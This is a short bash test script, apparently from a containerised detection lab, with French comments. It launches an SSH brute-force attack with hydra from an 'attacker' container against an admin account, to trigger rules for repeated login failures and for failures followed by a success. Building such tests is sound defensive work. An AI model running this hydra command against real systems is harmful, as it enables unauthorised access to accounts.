#!/bin/bash
# Test T2 : force brute SSH -> R1 (>= 20 échecs en 60 s) puis R2 (échecs puis succès).
#   docker compose exec attacker bash /scripts/bruteforce_ssh.sh
source /scripts/common.sh
log "hydra contre admin@${SSH_TARGET} (le bon mot de passe est en fin de liste)"
hydra -l admin -P /scripts/wordlist.txt -t 4 -f -I "ssh://${SSH_TARGET}"
log "terminé"
